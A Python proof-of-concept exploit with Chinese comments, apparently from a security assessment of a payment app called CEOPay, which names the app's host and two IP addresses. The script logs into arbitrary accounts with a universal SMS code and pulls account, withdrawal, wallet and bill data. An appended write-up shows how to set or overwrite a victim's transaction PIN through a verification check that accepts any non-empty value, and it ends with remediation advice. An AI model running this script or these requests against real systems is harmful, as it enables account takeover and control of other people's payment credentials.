#!/usr/bin/env python3
# CEOPay 万能 OTP + PIN fail-open 验证脚本（只读优先，不触发资金操作）
import argparse, sys, json
try:
    import requests
except ImportError:
    sys.exit("pip install requests")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="http://43.204.115.142 或 http://35.154.115.247")
    ap.add_argument("--host", default="web.ceopay.site", help="直连源站时用 Host 头")
    ap.add_argument("--phone", default="1234567890")
    ap.add_argument("--master", default="131415")
    a = ap.parse_args()

    s = requests.Session(); s.trust_env = False
    H = {"Host": a.host, "Content-Type": "application/json", "User-Agent": "okhttp/4.9.0"}
    base = a.base.rstrip("/")

    # 1. 二分确认万能码
    for code in (a.master, "131416"):
        r = s.post(base + "/app/auth/sms/login", headers=H,
                   json={"phone": a.phone, "code": code, "deviceId": "kb-poc", "deviceModel": "Android"}, timeout=20)
        print(f"[code={code}] {r.status_code} {len(r.content)}B {r.text[:120]}")

    # 2. 取 token
    r = s.post(base + "/app/auth/sms/login", headers=H,
               json={"phone": a.phone, "code": a.master, "deviceId": "kb-poc", "deviceModel": "Android"}, timeout=20)
    j = r.json()
    tok = (j.get("data") or {}).get("accessToken")
    if not tok:
        print("[!] 未取得 token（号未注册或万能码失效）"); return 1
    A = {"Host": a.host, "Authorization": "Bearer " + tok, "User-Agent": "okhttp/4.9.0"}
    print("[+] token OK, userId=", j["data"]["user"]["userId"])

    # 3. 只读业务面
    for ep in ("/app/user/me", "/app/user/withdraw-info", "/app/team/overview",
               "/app/wallet/tools", "/app/vip", "/app/user/bills"):
        rr = s.get(base + ep, headers=A, timeout=20)
        print(f"[{ep}] {rr.status_code} {len(rr.content)}B {rr.text[:200]}")

    # 4. PIN 校验 fail-open（会写数据，默认注释掉）
    # rr = s.post(base + "/app/user/pin", headers={**A, "Content-Type": "application/json"},
    #             json={"newPin": "135790", "smsCode": "abcdef"}, timeout=20)
    # print("[pin]", rr.status_code, rr.text[:120])
    # rr = s.get(base + "/app/user/me", headers=A, timeout=20)
    # print("[hasPin]", rr.json()["data"]["hasPin"])
    return 0

if __name__ == "__main__":
    sys.exit(main())

# ============================================================================
# 附：/app/user/pin smsCode 校验 fail-open 逐值实证
# finding 3496 / task#237；2026-11-13 01:12–01:16 UTC；镜像实例 43.204.115.142
# ============================================================================
#
# 【A. 前置：零短信取会话（每个测试码都换全新账号，避免 hasPin 状态污染）】
#   POST /app/auth/register
#   {"phone":"<新号>","username":"<新名>","password":"Test!2345",
#    "inviteCode":"CEO2026","code":"131415"}
#   -> 200 / 902B，返回 data.accessToken
#   （已注册号则直接 POST /app/auth/sms/login {"phone":"<号>","code":"131415",...}）
#
# 【B. 核心对照：POST /app/user/pin，Authorization: Bearer <token>】
#   请求体 {"newPin":"246813","smsCode":"<值>"}；接口不需要 oldPin
#
#     smsCode      响应                                                    hasPin
#     ----------   -----------------------------------------------------   ---------
#     111111       200 {"code":200,"message":"success","data":null}        false->true
#     222222       200 success                                             false->true
#     000000       200 success                                             false->true
#     999999       200 success                                             false->true
#     654321       200 success                                             false->true
#     123456       200 success                                             false->true
#     131416       200 success                                             false->true
#     abcdef       200 success                                             false->true
#     1            200 success                                             false->true
#     ""（空串）   200 {"code":401,"message":"Invalid verification code"}   不变
#     字段缺失     200 {"code":401,"message":"Invalid verification code"}   不变
#
#   => 只判「非空」，不校验内容、不校验归属、不校验是否真的发过码，典型 fail-open。
#   => 注意返回体是 HTTP 200 包着业务 code=401，别只看 HTTP 状态码。
#
# 【C. 影响实证：这个 PIN 是真实交易口令，不是摆设】
#   全新账号 → 先用垃圾码 abcdef 设 PIN=135790（200 success），再：
#   POST /app/wallet/bind
#   {"channelId":11,"account":"9876500001","pin":"000000","toolType":11,"cell":"9876500001"}
#     -> 200 {"code":400,"message":"Invalid PIN"}                      ← 错误 PIN 被真实比对拒绝
#   {"channelId":11,"account":"9876500001","pin":"135790","toolType":11,"cell":"9876500001"}
#     -> 200 {"code":400,"message":"Invalid verification code: missing required params"}
#                                                                       ← 越过 PIN 校验，进入下一步
#   => 垃圾码设的 PIN 被系统当作合法交易口令接受；接管会话者可静默覆盖受害人原支付 PIN，
#      掌握其绑卡/提现/交易的交易口令。
#
# 【D. 判据与常见失败原因】
#   成立：非空 smsCode 返回 code=200 且 /app/user/me 的 hasPin false->true。
#   不成立/异常排查：
#     - 全部 401：接口已修（按 (userId, 场景=PIN, otpId) 绑定并一次性消费），或 WAF 拦了请求体。
#     - code=200 但 hasPin 仍 false：账号已设过 PIN 或写库失败，换全新账号重测。
#     - /app/user/pin 404/502：后端未起（本次生产 35.154.115.247 的 /app/** 恒 502，
#       而静态资源 /m.html 200 正常，属 Spring Boot 上游宕机，不是漏洞失效）。
#     - 拿不到 token：手机号未注册（sms/login 返回 98B "This phone number is not registered"）
#       或万能码被封（对照 131416 应返回 88B "Invalid verification code"）。
#
# 【E. 修复建议】
#   1) smsCode 走与登录一致的严格校验：与 (userId, 场景=PIN, otpId) 绑定、一次性消费、5 分钟过期；
#   2) 禁止 fail-open：字段缺失/校验失败一律拒绝，并按用户维度做失败计数限流；
#   3) 变更 PIN 需旧 PIN 或口令会话二次确认，成功后踢出所有会话并通知用户；
#   4) 全量排查其它接口是否有同样的「只判空」实现。